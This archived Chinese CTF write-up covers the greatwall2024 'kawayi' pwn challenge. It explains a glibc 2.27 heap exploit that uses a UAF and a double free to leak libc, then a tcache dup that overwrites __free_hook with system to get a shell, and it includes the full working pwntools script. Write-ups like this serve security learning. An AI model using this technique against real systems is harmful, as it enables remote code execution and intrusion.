---
title: greatwall2024 初赛 - kawayi
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2024/03/31/kawayi
published_at: '2024-03-31'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- CTF
- pwn
- glibc2.27
- heap - tcache
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:032257b9ced25427ed3cbf3af01457d9b52feb79cd8042fa43761156d4fef1e9
---

> **原文标题**：greatwall2024 初赛 - kawayi
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2024/03/31/kawayi>
> **发布日期**：2024-03-31 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | x64 |
| RELRO | Full |
| Canary | on |
| NX | on |
| PIE | on |
| strip | no |
| libc | 2.27-3ubuntu1.6 |

## 解题思路

标准菜单题
允许申请0x430大的unsorted bin，有double free和uaf，考虑通过释放unsorted bin拿到libc，
然后打tcache dup写free_hook为system，再释放`b'/bin/sh\0'`的chunk就可以拿shell

## EXPLOIT

```iseeu
from pwn import *
context.terminal = ['tmux','splitw','-h']
GOLD_TEXT = lambda x: f'\x1b[33m{x}\x1b[0m'

def payload(lo:int):
    global sh
    if lo:
        sh = process('./kawayi')
        if lo & 2:
            gdb.attach(sh)
    else:
        context.proxy = (socks.SOCKS5, '127.0.0.1', 1080)
        sh = remote('192.168.16.186', 8888)
    libc = ELF('./libc.so.6')

    def addn(idx:int, size:int, cont:bytes, hooked:bool=False):
        sh.sendlineafter(b'exit', b'1')
        sh.sendlineafter(b'index', str(idx).encode())
        sh.sendlineafter(b'size', str(size).encode())
        sh.sendafter(b'talk', cont)

    def edit(idx:int, cont:bytes):
        sh.sendlineafter(b'exit', b'3')
        sh.sendlineafter(b'index', str(idx).encode())
        sh.sendafter(b'write', cont)

    def deln(idx:int):
        sh.sendlineafter(b'exit', b'2')
        sh.sendlineafter(b'index', str(idx).encode())

    def show(idx:int) -> bytes:
        sh.sendlineafter(b'exit', b'4')
        sh.sendlineafter(b'index?\n\n', str(idx).encode())
        return sh.recvline()

    def eout():
        sh.sendlineafter(b'exit', b'5')

    addn(0, 0x410, b' ')
    addn(1, 0x20, b' ') # prevent chunk 0 being merged into top chunk
    deln(0)
    ret = show(0)

    dumpArena = libc.symbols['__malloc_hook'] + (libc.symbols['__malloc_hook'] - libc.symbols['__realloc_hook']) * 2
    mainArena = u64(ret[:6] + b'\0\0') - 0x60 # sub unsorted bin offset
    libcBase = mainArena - dumpArena
    success(GOLD_TEXT(f'Leak libc: {hex(libcBase)}'))
    freeHook = libcBase + libc.symbols['__free_hook']
    system = libcBase + libc.symbols['system']

    # tcache dup
    deln(1)
    edit(1, p64(freeHook) + p64(0))
    deln(1)
    edit(1, p64(freeHook) + p64(0))
    addn(2, 0x20, p64(system))
    addn(3, 0x20, p64(system))
    # get shell
    edit(1, b'/bin/sh\0')
    deln(1)

    sh.clean()
    sh.interactive()
```

> 最后一分钟交的flag，真是蓟县
